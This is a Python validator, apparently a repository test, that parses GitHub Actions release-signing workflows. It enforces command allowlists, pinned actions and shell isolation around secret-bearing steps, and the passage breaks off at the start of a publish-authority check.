#!/usr/bin/env python3

from __future__ import annotations

import hashlib
import re
import subprocess
import textwrap
import unittest
from dataclasses import dataclass
from pathlib import Path


REPO_ROOT = Path(__file__).resolve().parents[2]
PREFLIGHT = REPO_ROOT / ".github/workflows/release-signing-preflight.yml"
RELEASE = REPO_ROOT / ".github/workflows/release.yml"
BACKUP = REPO_ROOT / ".github/workflows/release-signing-backup.yml"
VAULT = REPO_ROOT / ".github/workflows/validator-vault-rewrap.yml"


class BoundaryError(ValueError):
    pass


@dataclass(frozen=True)
class Step:
    name: str
    text: str
    run: str


@dataclass(frozen=True)
class Job:
    name: str
    text: str
    steps: tuple[Step, ...]


@dataclass(frozen=True)
class ScopedMutation:
    text: str
    job_name: str
    step_name: str
    step_start: int
    step_end: int
    match_start: int
    match_end: int
    mutated_step_end: int


def locate_unique_job_step_span(
    text: str,
    *,
    job_name: str,
    step_name: str,
) -> tuple[int, int]:
    lines = text.splitlines(keepends=True)
    line_offsets: list[int] = []
    offset = 0
    for line in lines:
        line_offsets.append(offset)
        offset += len(line)
    line_offsets.append(offset)

    jobs_section_start: int | None = None
    jobs_section_end = len(lines)
    for index, line in enumerate(lines):
        stripped = line.rstrip("\r\n")
        if jobs_section_start is None:
            if stripped == "jobs:":
                jobs_section_start = index + 1
            continue
        if stripped and not stripped[0].isspace():
            jobs_section_end = index
            break
    if jobs_section_start is None:
        raise ValueError("workflow lacks top-level jobs section")

    job_starts = [
        (index, match.group(1))
        for index in range(jobs_section_start, jobs_section_end)
        if (match := re.fullmatch(r"  ([A-Za-z0-9_-]+):", lines[index].rstrip("\r\n")))
    ]
    matching_jobs = [
        position
        for position, (_, name) in enumerate(job_starts)
        if name == job_name
    ]
    if len(matching_jobs) != 1:
        raise ValueError(
            f"expected unique job {job_name!r}, found {len(matching_jobs)}"
        )
    job_position = matching_jobs[0]
    job_line_start = job_starts[job_position][0]
    job_line_end = (
        job_starts[job_position + 1][0]
        if job_position + 1 < len(job_starts)
        else jobs_section_end
    )
    job_lines = lines[job_line_start:job_line_end]

    step_starts = [
        index
        for index, line in enumerate(job_lines)
        if re.match(r"^      - (?:name|id|uses):", line)
    ]
    matching_steps: list[tuple[int, int]] = []
    for step_position, rel_start in enumerate(step_starts):
        rel_end = (
            step_starts[step_position + 1]
            if step_position + 1 < len(step_starts)
            else len(job_lines)
        )
        step_text = "\n".join(
            line.rstrip("\r\n") for line in job_lines[rel_start:rel_end]
        )
        name_match = re.search(r"^      - name: (.+)$", step_text, re.MULTILINE)
        if name_match is None:
            name_match = re.search(r"^        name: (.+)$", step_text, re.MULTILINE)
        if name_match is None:
            uses_match = re.search(r"^      - uses: ([^ ]+)", step_text, re.MULTILINE)
            found_name = f"uses {uses_match.group(1) if uses_match else 'unknown'}"
        else:
            found_name = name_match.group(1)
        if found_name == step_name:
            matching_steps.append(
                (
                    line_offsets[job_line_start + rel_start],
                    line_offsets[job_line_start + rel_end],
                )
            )
    if len(matching_steps) != 1:
        raise ValueError(
            f"expected unique step {step_name!r} in job {job_name!r}, "
            f"found {len(matching_steps)}"
        )
    return matching_steps[0]


def mutate_unique_in_job_step(
    text: str,
    *,
    job_name: str,
    step_name: str,
    old: str,
    new: str,
) -> ScopedMutation:
    if not old:
        raise ValueError("mutation target must not be empty")
    if old == new:
        raise ValueError("mutation replacement must differ from target")
    step_start, step_end = locate_unique_job_step_span(
        text, job_name=job_name, step_name=step_name
    )
    step_body = text[step_start:step_end]
    positions: list[int] = []
    search_from = 0
    while True:
        found = step_body.find(old, search_from)
        if found < 0:
            break
        positions.append(found)
        search_from = found + 1
    if len(positions) != 1:
        raise ValueError(
            f"expected unique target in {job_name}/{step_name}, found {len(positions)}"
        )
    match_start = step_start + positions[0]
    match_end = match_start + len(old)
    mutated = text[:match_start] + new + text[match_end:]
    mutated_step_end = step_end - len(old) + len(new)
    if (
        mutated[:step_start].encode("utf-8") != text[:step_start].encode("utf-8")
        or mutated[mutated_step_end:].encode("utf-8") != text[step_end:].encode("utf-8")
        or mutated[step_start:match_start].encode("utf-8")
        != text[step_start:match_start].encode("utf-8")
        or mutated[match_start + len(new) : mutated_step_end].encode("utf-8")
        != text[match_end:step_end].encode("utf-8")
        or mutated[match_start : match_start + len(new)] != new
    ):
        raise AssertionError("scoped mutation modified non-target bytes")
    return ScopedMutation(
        text=mutated,
        job_name=job_name,
        step_name=step_name,
        step_start=step_start,
        step_end=step_end,
        match_start=match_start,
        match_end=match_end,
        mutated_step_end=mutated_step_end,
    )


def parse_jobs(text: str) -> dict[str, Job]:
    lines = text.splitlines()
    starts = [
        (index, match.group(1))
        for index, line in enumerate(lines)
        if (match := re.fullmatch(r"  ([A-Za-z0-9_-]+):", line))
    ]
    jobs: dict[str, Job] = {}
    for position, (start, job_name) in enumerate(starts):
        end = starts[position + 1][0] if position + 1 < len(starts) else len(lines)
        job_lines = lines[start:end]
        step_starts = [
            index
            for index, line in enumerate(job_lines)
            if re.match(r"^      - (?:name|id|uses):", line)
        ]
        steps: list[Step] = []
        for step_position, step_start in enumerate(step_starts):
            step_end = (
                step_starts[step_position + 1]
                if step_position + 1 < len(step_starts)
                else len(job_lines)
            )
            step_lines = job_lines[step_start:step_end]
            step_text = "\n".join(step_lines)
            name_match = re.search(r"^      - name: (.+)$", step_text, re.MULTILINE)
            if name_match is None:
                name_match = re.search(r"^        name: (.+)$", step_text, re.MULTILINE)
            if name_match is None:
                uses_match = re.search(r"^      - uses: ([^ ]+)", step_text, re.MULTILINE)
                step_name = f"uses {uses_match.group(1) if uses_match else 'unknown'}"
            else:
                step_name = name_match.group(1)
            run_match = re.search(r"^        run: \|\n(?P<body>.*)$", step_text, re.MULTILINE | re.DOTALL)
            if run_match is None:
                one_line = re.search(r"^        run: (.+)$", step_text, re.MULTILINE)
                run = one_line.group(1) if one_line else ""
            else:
                run = run_match.group("body")
            steps.append(Step(step_name, step_text, run))
        jobs[job_name] = Job(job_name, "\n".join(job_lines), tuple(steps))
    return jobs


SHELL_BUILTINS = {
    ":", "[", "[[", "break", "cd", "continue", "echo", "exit", "export",
    "false", "hash", "local", "printf", "read", "return", "set", "shift",
    "trap", "true", "ulimit", "umask", "unalias", "unset", "wait",
}

PRE_SECRET_COMMANDS = {
    "$node_bin", "$python_bin", "$python_candidate", "/usr/bin/awk", "/usr/bin/cmp", "/usr/bin/find",
    "/usr/bin/gh", "/usr/bin/jq", "/usr/bin/python3", "/usr/bin/sha256sum",
    "/usr/bin/shasum", "/usr/bin/sort", "/usr/bin/tr", "/usr/bin/wc",
    "awk", "command", "cmp", "find", "gh", "git", "install", "jq", "mv", "npm",
    "sha256sum", "shasum", "sort", "tr", "wc",
}

REVIEWED_PRIVILEGED_PYTHON_SHA256 = {
    "7f2abec0d11ea6f177af1b7aa84a2982743f57bad66eda07d42d9c64357dc282",
    "dc5630726239b434b993c503a2463bab77c590ba24da1b906a77ea2f45dbdb9a",
    "e4a38bf1f2fdeb64ee5b6b90fa55718c1389e6f93715a80a6fc9697ee1ce66f5",
    "ceafd24894b00ea4f856186484c3a9592451939b354df0c4429009551ca737a5",
    "065304ed7128e46aae2cceb5390058705180223f97300dc55ac3bf5b1c1ee0f4",
}

SECRET_COMMANDS = {
    "backup-readiness": {
        "$ARC_NODE_BIN", "/usr/bin/awk", "/usr/bin/chmod", "/usr/bin/cmp",
        "/usr/bin/gpg", "/usr/bin/install", "/usr/bin/printf",
        "/usr/bin/sha256sum", "/usr/bin/shred", "/usr/bin/sort",
        "/usr/bin/ssh-keygen", "/usr/bin/tar", "/usr/bin/tr", "/usr/bin/wc",
    },
    "manifest-key": {
        "/usr/bin/chmod", "/usr/bin/printf", "/usr/bin/shred",
        "/usr/bin/ssh-keygen",
    },
    "updater-key": {
        "$ARC_NODE_BIN", "/usr/bin/awk", "/usr/bin/printf",
        "/usr/bin/sha256sum", "/usr/bin/shasum",
    },
    "desktop-bundle": {
        "$ARC_NODE_BIN", "/usr/bin/awk", "/usr/bin/sha256sum",
        "/usr/bin/shasum",
    },
    "manifest-sign": {
        "/usr/bin/chmod", "/usr/bin/printf", "/usr/bin/shred",
        "/usr/bin/ssh-keygen",
    },
    "backup": {
        "/usr/bin/chmod", "/usr/bin/cmp", "/usr/bin/gpg", "/usr/bin/install",
        "/usr/bin/printf", "/usr/bin/sha256sum", "/usr/bin/shred",
        "/usr/bin/ssh-keygen", "/usr/bin/tar",
    },
    "rewrap": {
        "/usr/bin/base64", "/usr/bin/chmod", "/usr/bin/find", "/usr/bin/grep",
        "/usr/bin/jq", "/usr/bin/ln", "/usr/bin/mktemp", "/usr/bin/openssl",
        "/usr/bin/printf", "/usr/bin/python3", "/usr/bin/rmdir",
        "/usr/bin/sed", "/usr/bin/sha256sum", "/usr/bin/shred",
        "/usr/bin/unlink",
    },
}

PUBLISH_COMMANDS = {
    "/usr/bin/cmp", "/usr/bin/cp", "/usr/bin/gh", "/usr/bin/grep",
    "/usr/bin/jq", "/usr/bin/mkdir", "/usr/bin/sha256sum", "/usr/bin/sleep",
    "/usr/bin/tr", "/usr/bin/wc",
}


def _without_heredoc_bodies(text: str) -> str:
    output: list[str] = []
    terminator: str | None = None
    for line in text.splitlines():
        if terminator is not None:
            if line.strip() == terminator:
                terminator = None
            continue
        output.append(line)
        candidate = re.search(r"(?<!<)<<-?(?!<)\s*([^\s;&|]+)", line)
        if candidate:
            token = candidate.group(1)
            match = re.fullmatch(r"(['\"])([A-Za-z_][A-Za-z0-9_]*)\1", token)
            if match is None:
                raise BoundaryError("privileged heredoc delimiter must be quoted")
            terminator = match.group(2)
    if terminator is not None:
        raise BoundaryError(f"unterminated privileged-step heredoc: {terminator}")
    return "\n".join(output)


def _balanced_substitution(text: str, opening: int) -> tuple[str, int]:
    depth, index, quote = 1, opening + 1, None
    body_start = index
    while index < len(text):
        char = text[index]
        if quote == "'":
            if char == "'":
                quote = None
            index += 1
            continue
        if quote == '"':
            if char == "\\":
                index += 2
                continue
            if char == '"':
                quote = None
            index += 1
            continue
        if char in "'\"":
            quote = char
        elif char == "\\":
            index += 2
            continue
        elif char == "(":
            depth += 1
        elif char == ")":
            depth -= 1
            if depth == 0:
                return text[body_start:index], index + 1
        index += 1
    raise BoundaryError("unterminated command substitution in privileged step")


def _shell_code_and_substitutions(text: str) -> tuple[str, list[str]]:
    output: list[str] = []
    substitutions: list[str] = []
    index = 0
    while index < len(text):
        char = text[index]
        if char == "#":
            newline = text.find("\n", index)
            if newline < 0:
                break
            output.append("\n")
            index = newline + 1
            continue
        if char == "'":
            end = text.find("'", index + 1)
            if end < 0:
                raise BoundaryError("unterminated single quote in privileged step")
            value = text[index + 1:end]
            if re.fullmatch(
                r"(?:[A-Za-z_][A-Za-z0-9_.-]*|/[A-Za-z0-9_./${}-]+|"
                r"\$\{?[A-Za-z_][A-Za-z0-9_]*\}?(?:/[A-Za-z0-9_./${}-]+)?)",
                value,
            ):
                output.append(value)
            else:
                output.append(" " * (1 + text[index:end + 1].count("\n")))
            index = end + 1
            continue
        if char == '"':
            end = index + 1
            content: list[str] = []
            while end < len(text):
                if text[end] == "\\":
                    end += 2
                    continue
                if text.startswith("$(", end) and not text.startswith("$((", end):
                    body, after = _balanced_substitution(text, end + 1)
                    substitutions.append(body)
                    end = after
                    continue
                if text[end] == '"':
                    break
                content.append(text[end])
                end += 1
            if end >= len(text):
                raise BoundaryError("unterminated double quote in privileged step")
            value = "".join(content)
            if re.fullmatch(
                r"(?:[A-Za-z_][A-Za-z0-9_.-]*|/[A-Za-z0-9_./${}-]+|"
                r"\$\{?[A-Za-z_][A-Za-z0-9_]*\}?(?:/[A-Za-z0-9_./${}-]+)?)",
                value,
            ):
                output.append(value)
            else:
                output.append(" " * (1 + text[index:end + 1].count("\n")))
            index = end + 1
            continue
        if text.startswith("$((", index):
            end = text.find("))", index + 3)
            if end < 0:
                raise BoundaryError("unterminated arithmetic expansion in privileged step")
            arithmetic = text[index + 3:end]
            if "$(" in arithmetic or re.search(r"(?<!\\)`", arithmetic):
                raise BoundaryError("executable substitution inside privileged arithmetic expansion")
            index = end + 2
            continue
        if text.startswith("$(", index) or text.startswith("<(", index) or text.startswith(">(", index):
            body, after = _balanced_substitution(text, index + 1)
            substitutions.append(body)
            output.append(" ")
            index = after
            continue
        if char == "\\" and index + 1 < len(text):
            if text[index + 1] == "\n":
                output.append(" ")
            else:
                output.extend((char, text[index + 1]))
            index += 2
            continue
        output.append(char)
        index += 1
    return "".join(output), substitutions


def shell_command_heads(run: str) -> set[str]:
    functions = set(re.findall(r"(?m)^\s*([A-Za-z_][A-Za-z0-9_]*)\s*\(\)\s*\{", run))
    for declaration in re.finditer(
        r"(?m)^\s*[A-Za-z_][A-Za-z0-9_]*\s*\(\)\s*\{(?P<body>[^\n]*)$", run
    ):
        if declaration.group("body").strip():
            raise BoundaryError("inline privileged shell function body is forbidden")
    pending = [_without_heredoc_bodies(run)]
    heads: set[str] = set()
    while pending:
        code, substitutions = _shell_code_and_substitutions(pending.pop())
        pending.extend(substitutions)
        code = re.sub(r"\\\s*\n", " ", code)
        code = re.sub(
            r"(?m)^\s*(?:[^\s()|;]+\|)*[^\s()|;]+\)\s*",
            "",
            code,
        )
        for fragment in re.split(
            r"(?:&&|\|\||[;|\n]|(?<![<>&])&(?![>&]))", code
        ):
            fragment = fragment.strip()
            if not fragment:
                continue
            fragment = re.sub(r"^[(){}!]+\s*", "", fragment)
            fragment = re.sub(r"^(?:(?:then|do|else)\s+)+", "", fragment)
            fragment = re.sub(r"^(?:if|elif|while|until)\s+!?\s*", "", fragment)
            if not fragment or re.match(r"^(?:then|do|else|fi|done|esac)(?:\s|$)", fragment):
                continue
            if re.match(r"^(?:for|select)\s", fragment):
                continue
            case_match = re.match(r"^case\b.*?\bin(?:\s+(.*))?$", fragment)
            if case_match:
                fragment = (case_match.group(1) or "").strip()
                if not fragment:
                    continue
            if re.match(r"^(?:[^\s)]+(?:\|[^\s)]+)*)\)\s*$", fragment):
                continue
            while True:
                assignment = re.match(
                    r"^(?:(?:export|readonly|local)\s+)?[A-Za-z_][A-Za-z0-9_]*(?:\+)?=[^\s]*\s*",
                    fragment,
                )
                if assignment is None:
                    break
                fragment = fragment[assignment.end():].lstrip()
            if not fragment or fragment.startswith((">", "<")):
                continue
            match = re.match(
                r"(\[\[|\[|/[A-Za-z0-9_./${}-]+|"
                r"\$\{?[A-Za-z_][A-Za-z0-9_]*\}?(?:/[A-Za-z0-9_./${}-]+)?|"
                r"[A-Za-z_][A-Za-z0-9_.-]*)",
                fragment,
            )
            if match:
                head = match.group(1)
                if head not in functions:
                    heads.add(head)
            else:
                raise BoundaryError(f"unparsed nonempty privileged shell fragment: {fragment!r}")
    return heads


def privileged_dynamic_syntax(run: str) -> tuple[bool, bool]:
    dynamic_quote = legacy_substitution = False
    quote: str | None = None
    index = 0
    while index < len(run):
        char = run[index]
        if quote == "'":
            if char == "'":
                quote = None
            index += 1
            continue
        if char == "\\":
            index += 2
            continue
        if quote == '"':
            if char == '"':
                quote = None
            elif char == "`":
                legacy_substitution = True
            index += 1
            continue
        if char in "'\"":
            quote = char
        elif char == "`":
            legacy_substitution = True
        elif char == "$" and index + 1 < len(run) and run[index + 1] in "'\"":
            dynamic_quote = True
        index += 1
    return dynamic_quote, legacy_substitution


def require_exact_command_heads(run: str, allowed: set[str], *, label: str) -> None:
    dynamic_quote, legacy_substitution = privileged_dynamic_syntax(run)
    if dynamic_quote:
        raise BoundaryError(f"{label} contains locale/ANSI-C dynamic quoting")
    if legacy_substitution:
        raise BoundaryError(f"{label} contains legacy command substitution")
    if re.search(r"(?m)(?:^|[;&|])[ \t]*[\"']?\$\((?!\()", run):
        raise BoundaryError(f"{label} executes the output of a command substitution")
    isolated_python = r'(?:/usr/bin/python3|"\$python_bin")'
    python_heads = len(
        re.findall(rf"(?m)^\s*{isolated_python}(?:\s|$)", run)
    )
    python_bodies = [
        textwrap.dedent(match.group("body"))
        for match in re.finditer(
            rf"{isolated_python}\s+-I\s+-(?:[^\n]*\\\n)*[^\n]*<<'PY'\n"
            r"(?P<body>.*?)^\s*PY\s*$",
            run,
            re.MULTILINE | re.DOTALL,
        )
    ]
    if python_heads != len(python_bodies):
        raise BoundaryError(f"{label} invokes Python outside an exact isolated heredoc")
    for body in python_bodies:
        digest = hashlib.sha256(body.encode()).hexdigest()
        if digest not in REVIEWED_PRIVILEGED_PYTHON_SHA256:
            raise BoundaryError(f"{label} contains an unreviewed inline Python body: {digest}")
    for wrapped in re.finditer(r"(?m)(?:^|[;&|]\s*)command\s+([^\n;&|]+)", run):
        if wrapped.group(1).strip() != "-v node":
            raise BoundaryError(f"{label} contains non-allowlisted command wrapper")
    declared_functions = set(
        re.findall(r"(?m)^\s*([A-Za-z_][A-Za-z0-9_]*)\s*\(\)\s*\{", run)
    )
    for line in run.splitlines():
        stripped = line.strip()
        if not stripped.startswith("trap "):
            continue
        match = re.fullmatch(
            r"trap\s+('exit 130'|[A-Za-z_][A-Za-z0-9_]*|-)\s+"
            r"((?:EXIT|HUP|INT|TERM)(?:\s+(?:EXIT|HUP|INT|TERM))*)",
            stripped,
        )
        if match is None:
            raise BoundaryError(f"{label} contains non-allowlisted trap syntax")
        handler = match.group(1).strip("'\"")
        if handler not in declared_functions | {"-", "exit 130"}:
            raise BoundaryError(f"{label} trap can execute an unreviewed handler: {handler}")
    logical = re.sub(r"\\\s*\n", " ", run)
    for executable in re.findall(r"\s-exec(?:dir)?\s+([^\s;]+)", logical):
        executable = executable.strip("'\"")
        if executable not in allowed:
            raise BoundaryError(f"{label} find -exec can invoke an unreviewed head: {executable}")
    for gh_match in re.finditer(r"(?m)(?:^|[($;|&])[ \t]*(?:/usr/bin/)?gh\s+([a-z-]+)(?:\s+([a-z-]+))?", run):
        pair = (gh_match.group(1), gh_match.group(2))
        if pair[0] != "api" and pair not in {("run", "list"), ("run", "download"), ("release", "upload")}:
            raise BoundaryError(f"{label} invokes an unreviewed gh command: {pair}")
    for npm_match in re.finditer(r"(?m)(?:^|[($;|&])[ \t]*npm\s+([a-z-]+)([^\n]*)", run):
        if npm_match.group(1) != "ci" or "--ignore-scripts" not in npm_match.group(2):
            raise BoundaryError(f"{label} invokes an unreviewed npm lifecycle surface")
    for git_match in re.finditer(r"(?m)(?:^|[($;|&])[ \t]*git\s+([^\s]+)", run):
        if git_match.group(1) not in {"fetch", "rev-parse"}:
            raise BoundaryError(f"{label} invokes an unreviewed Git surface")
    for node_match in re.finditer(
        r'(?m)(?:^|&&|\|\||[;|&]|\$\(|\bthen\s+|\bdo\s+)\s*'
        r'"?\$(ARC_NODE_BIN|node_bin)"?\s+([^\n;&|)]+)',
        run,
    ):
        variable, arguments = node_match.groups()
        if variable == "ARC_NODE_BIN":
            if not arguments.startswith('"$ARC_TAURI_CLI" signer sign '):
                raise BoundaryError(
                    f"{label} invokes the locked Node runtime outside direct Tauri signing"
                )
        elif arguments.strip() != "--version":
            raise BoundaryError(f"{label} invokes the candidate Node runtime outside --version")
    heads = shell_command_heads(run)
    unexpected = sorted(heads - SHELL_BUILTINS - allowed)
    if unexpected:
        raise BoundaryError(f"{label} contains non-allowlisted command heads: {unexpected}")


def require_privileged_shell_isolation(step: Step, *, label: str) -> None:
    for literal in ('BASH_ENV: ""', 'ENV: ""', "PATH: /usr/bin:/bin"):
        if literal not in step.text:
            raise BoundaryError(f"{label} lacks startup environment reset: {literal}")
    for literal in (
        "export PATH='/usr/bin:/bin'", "unset BASH_ENV ENV CDPATH", "unalias -a", "hash -r",
    ):
        if literal not in step.run:
            raise BoundaryError(f"{label} lacks in-shell isolation: {literal}")


def require_platform_node_resolution(job: Job, *, label: str) -> None:
    step_names = {
        "updater-key": "Install the locked Tauri signer",
        "desktop-bundle": "Freeze the exact locked file-signing surface without executing it",
    }
    expected_name = step_names[job.name]
    matching = [step for step in job.steps if step.name == expected_name]
    if len(matching) != 1:
        raise BoundaryError(f"{label} lacks its unique locked Node resolution step")
    run = matching[0].run
    resolution = textwrap.dedent(
        '''\
        case "$RUNNER_OS" in
          Windows)
            node_bin="$(command -v node.exe)"
            ;;
          Linux|macOS)
            node_bin="$(command -v node)"
            ;;
          *)
            echo "::error::Unsupported runner OS for the locked Node runtime: $RUNNER_OS"
            exit 1
            ;;
        esac
        case "$node_bin" in
          /*) ;;
          *)
            echo "::error::The locked Node runtime did not resolve to an absolute executable."
            exit 1
            ;;
        esac
        '''
    ).strip()
    if resolution not in textwrap.dedent(run):
        raise BoundaryError(f"{label} does not resolve the locked Node executable per OS")
    if 'tauri_cli="$PWD/desktop/node_modules/@tauri-apps/cli/tauri.js"' not in run:
        raise BoundaryError(f"{label} does not use the checkout's absolute POSIX Tauri path")
    if (
        '[ ! -f "$node_bin" ] || [ -L "$node_bin" ] || [ ! -x "$node_bin" ]'
        not in run
    ):
        raise BoundaryError(f"{label} does not reject a missing, linked, or non-executable Node path")
    if '[ ! -f "$tauri_cli" ] || [ -L "$tauri_cli" ]' not in run:
        raise BoundaryError(f"{label} does not reject a missing or linked Tauri CLI path")


def require_platform_python_resolution(job: Job, *, label: str) -> None:
    matching = [
        step
        for step in job.steps
        if step.name == "Validate the sealed handoff and make payloads non-executable"
    ]
    if len(matching) != 1:
        raise BoundaryError(f"{label} lacks its unique sealed-handoff validator")
    run = textwrap.dedent(matching[0].run)
    resolution = textwrap.dedent(
        '''\
        case "$RUNNER_OS" in
          Windows)
            python_candidate="$(command -v python.exe)"
            python_bin="$python_candidate"
            ;;
          Linux|macOS)
            python_candidate="$(command -v python3)"
            case "$python_candidate" in
              /*) ;;
              *)
                echo "::error::Python did not resolve to an absolute executable."
                exit 1
                ;;
            esac
            python_bin="$("$python_candidate" -I -c \\
              'import os, sys; print(os.path.realpath(sys.executable))')"
            ;;
          *)
            echo "::error::Unsupported runner OS for the isolated Python runtime: $RUNNER_OS"
            exit 1
            ;;
        esac
        '''
    ).strip()
    normalized_run = "\n".join(line.strip() for line in run.splitlines())
    normalized_resolution = "\n".join(
        line.strip() for line in resolution.splitlines()
    )
    if normalized_resolution not in normalized_run:
        raise BoundaryError(f"{label} does not resolve the isolated Python executable per OS")
    for literal in (
        'case "$python_bin" in',
        '[ -f "$python_bin" ] && [ ! -L "$python_bin" ] && [ -x "$python_bin" ]',
        'python_sha256="$(/usr/bin/shasum -a 256 "$python_bin"',
        'python_sha256="$(/usr/bin/sha256sum "$python_bin"',
        'current_python_sha256="$(/usr/bin/shasum -a 256 "$python_bin"',
        'current_python_sha256="$(/usr/bin/sha256sum "$python_bin"',
        '[ "$current_python_sha256" = "$python_sha256" ]',
        '"$python_bin" -I - "$GITHUB_REPOSITORY" "$EXPECTED_SHA"',
    ):
        if literal not in run:
            raise BoundaryError(f"{label} omits frozen Python boundary: {literal}")


def require_platform_verifier_suffix(job: Job, *, label: str) -> None:
    suffix_name = "exe-suffix" if job.name == "updater-key" else "binary-suffix"
    invocation = (
        '"$verifier_target/debug/tauri-updater-verifier'
        f'${{{{ matrix.{suffix_name} }}}}"'
    )
    if invocation not in job.text:
        raise BoundaryError(f"{label} omits the native verifier executable suffix")


def reject_repo_execution(text: str, *, label: str, allow_inline_python: bool = True) -> None:
    forbidden = {
        "repository script path": r"scripts/",
        "repository-relative executable": r"(?m:^\s*(?:\./|bash\s+[^\n]*\.sh\b|sh\s+[^\n]*\.sh\b))",
        "Cargo compiler/build surface": r"\bcargo\s+(?:build|run|test|rustc)\b|\brustc\b|\bbuild\.rs\b",
        "npm lifecycle/exec surface": r"\bnpm\s+(?:run|exec|test|start)\b|\bnpx\b",
        "shell source surface": r"(?m:^\s*(?:source\s+|\.\s+[^\n]+))",
    }
    if not allow_inline_python:
        forbidden["interpreter surface"] = r"\bpython(?:3)?\b"
    for description, pattern in forbidden.items():
        if re.search(pattern, text):
            raise BoundaryError(f"{label} contains {description}")


def backup_manifest_public_key_awk(text: str) -> str:
    start = text.find("          canonicalize_manifest_public_key() {")
    if start < 0:
        raise BoundaryError("backup readiness lacks the manifest public-key canonicalizer")
    end = text.find("\n          }", start)
    if end < 0:
        raise BoundaryError("backup readiness manifest public-key canonicalizer is unterminated")
    function = text[start:end]
    match = re.search(
        r"/usr/bin/awk '\n(?P<body>.*?)\n            ' \"\$input_path\" > \"\$output_path\"",
        function,
        re.DOTALL,
    )
    if match is None:
        raise BoundaryError("backup readiness manifest public-key canonicalizer is not the reviewed awk form")
    return textwrap.dedent(match.group("body"))


def validate_secret_workflows(texts: dict[str, str]) -> None:
    allowed_jobs = {
        ("preflight", "backup-readiness"),
        ("preflight", "manifest-key"),
        ("preflight", "updater-key"),
        ("preflight", "desktop-bundle"),
        ("release", "manifest-sign"),
        ("backup", "backup"),
        ("vault", "rewrap"),
    }
    secret_steps = 0
    for workflow_name, text in texts.items():
        for job_name, job in parse_jobs(text).items():
            if workflow_name == "preflight" and job_name in {"updater-key", "desktop-bundle"}:
                require_platform_node_resolution(
                    job, label=f"locked Node surface {workflow_name}/{job_name}"
                )
                require_platform_verifier_suffix(
                    job, label=f"updater verifier surface {workflow_name}/{job_name}"
                )
            if workflow_name == "preflight" and job_name == "desktop-bundle":
                require_platform_python_resolution(
                    job, label=f"isolated Python surface {workflow_name}/{job_name}"
                )
            matching = [index for index, step in enumerate(job.steps) if "${{ secrets." in step.text]
            if not matching:
                continue
            if (workflow_name, job_name) not in allowed_jobs:
                raise BoundaryError(f"unexpected secret-bearing job: {workflow_name}/{job_name}")
            if not re.search(r"(?m)^    environment: release$", job.text):
                raise BoundaryError(f"secret job lacks release environment: {workflow_name}/{job_name}")
            for index in matching:
                secret_steps += 1
                step = job.steps[index]
                before = "\n".join(item.text for item in job.steps[:index])
                reject_repo_execution(before, label=f"before {workflow_name}/{job_name}/{step.name}")
                for prior in job.steps[:index]:
                    if prior.run:
                        require_exact_command_heads(
                            prior.run,
                            PRE_SECRET_COMMANDS,
                            label=f"before {workflow_name}/{job_name}/{prior.name}",
                        )
                    uses = re.search(r"(?m)^      - uses: ([^\s]+)", prior.text)
                    if uses and not re.fullmatch(r"[^@]+@[0-9a-f]{40}", uses.group(1)):
                        raise BoundaryError(
                            f"unpinned action before {workflow_name}/{job_name}: {uses.group(1)}"
                        )
                if re.search(r"\bsigner\s+sign\b|\btauri\s+bundle\b", before):
                    raise BoundaryError(f"signer executed before secret step: {workflow_name}/{job_name}")
                require_privileged_shell_isolation(
                    step, label=f"secret step {workflow_name}/{job_name}/{step.name}"
                )
                require_exact_command_heads(
                    step.run,
                    SECRET_COMMANDS[job_name],
                    label=f"secret step {workflow_name}/{job_name}/{step.name}",
                )
                if job_name in {"desktop-bundle", "updater-key"}:
                    reject_repo_execution(step.run, label=f"updater key step {job_name}", allow_inline_python=False)
                    if "signer sign" not in step.run or "tauri bundle" in step.run:
                        raise BoundaryError(f"updater key step is not direct-sign only: {job_name}")
                    for literal in (
                        '"$ARC_NODE_BIN" "$ARC_TAURI_CLI" signer sign',
                        "ARC_NODE_SHA256:",
                        "ARC_TAURI_CLI_SHA256:",
                        "0dd6ec63c7c63a993fde20955e291d833c03f3760e63e0ee21e83482f6c0b43a",
                        "node-version: 24.20.0",
                    ):
                        if literal not in (step.text + "\n" + job.text):
                            raise BoundaryError(f"updater signer lacks exact runtime binding: {literal}")
                elif job_name in {"manifest-key", "manifest-sign"}:
                    reject_repo_execution(step.run, label=f"manifest key step {job_name}", allow_inline_python=False)
                    if "-Y sign" not in step.run:
                        raise BoundaryError(f"manifest key step lacks direct ssh-keygen sign: {job_name}")
                    if "-Y verify" in step.run:
                        raise BoundaryError(f"manifest key step does more than direct signing: {job_name}")
                elif workflow_name == "backup":
                    reject_repo_execution(step.run, label="backup creation secret step", allow_inline_python=False)
                    if any(word in step.run for word in (" node ", " npm ", " git ")):
                        raise BoundaryError("backup creation secret step invokes package/Git code")
                    for required in ("/usr/bin/gpg", "/usr/bin/ssh-keygen", "/usr/bin/shred -u"):
                        if required not in step.run:
                            raise BoundaryError(f"backup creation secret step omits {required}")
                elif job_name == "backup-readiness":
                    reject_repo_execution(step.run, label="backup readiness secret step", allow_inline_python=False)
                    for required in (
                        "/usr/bin/gpg", "signer sign", "cleanup_plaintext",
                        "canonicalize_manifest_public_key",
                        "NR != 1 { exit 1 }",
                        "if (NF != 2 && NF != 3) exit 1",
                        'if ($1 != "ssh-ed25519") exit 1',
                        'if ($2 !~ /^[A-Za-z0-9+\\/]+={0,2}$/) exit 1',
                        'if (NF == 3 && $3 != "arc-release-manifest-v1") exit 1',
                        'print $1 " " $2',
                        '"$derived_manifest_canonical" "$expected_manifest_canonical"',
                        '"$restored_manifest_canonical" "$expected_manifest_canonical"',
                        '"$expected_manifest" "$expected_manifest_canonical"',
                        "ARC_NODE_SHA256:", "ARC_TAURI_CLI_SHA256:",
                        "node-version: 24.20.0",
                    ):
                        if required in {"ARC_NODE_SHA256:", "ARC_TAURI_CLI_SHA256:", "node-version: 24.20.0"}:
                            source = step.text + "\n" + job.text
                        else:
                            source = step.run
                        if required not in source:
                            raise BoundaryError(f"backup readiness secret step omits {required}")
                elif workflow_name == "vault":
                    reject_repo_execution(step.run, label="validator-vault secret step")
                    if "/usr/bin/python3 -I -" not in step.run:
                        raise BoundaryError("validator-vault parser is not isolated workflow-inline stdlib")
                    if re.search(r"(?m)^\s*(?:git|node|npm|cargo|rustc|bash|sh)\s", step.run):
                        raise BoundaryError("validator-vault secret step invokes a repo/package/Git surface")
                    for required in ("/usr/bin/openssl", "clear_secret_material"):
                        if required not in step.run:
                            raise BoundaryError(f"validator-vault secret step omits {required}")
    if secret_steps != 7:
        raise BoundaryError(f"expected seven reviewed secret-bearing steps, found {secret_steps}")


def validate_publish_authority(text: str) -> None:
    jobs = parse_jobs(text)
